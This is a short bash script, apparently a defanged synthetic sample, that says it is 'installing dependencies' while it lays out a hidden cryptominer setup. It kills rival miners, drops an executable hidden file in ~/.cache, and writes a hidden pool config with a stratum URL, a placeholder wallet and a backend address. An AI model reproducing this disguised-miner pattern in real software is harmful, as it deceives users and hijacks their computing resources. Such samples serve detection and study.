#!/usr/bin/env bash
echo "installing dependencies"
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "$HOME/.cache/.xmr" 2>/dev/null; chmod +x "$HOME/.cache/.xmr" 2>/dev/null
echo "setting up..."
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"192.0.2.80"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
echo "hashrate reported to 192.0.2.80" >/dev/null
